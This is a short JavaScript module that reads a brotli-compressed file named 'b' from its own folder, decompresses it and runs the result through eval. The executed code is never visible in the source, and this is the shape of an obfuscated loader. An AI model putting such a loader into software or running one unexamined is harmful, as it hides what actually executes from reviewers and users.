import f from'fs'
import{brotliDecompressSync as b}from'zlib'
const d=import.meta.dirname
eval(''+b(f.readFileSync(d+'/b')))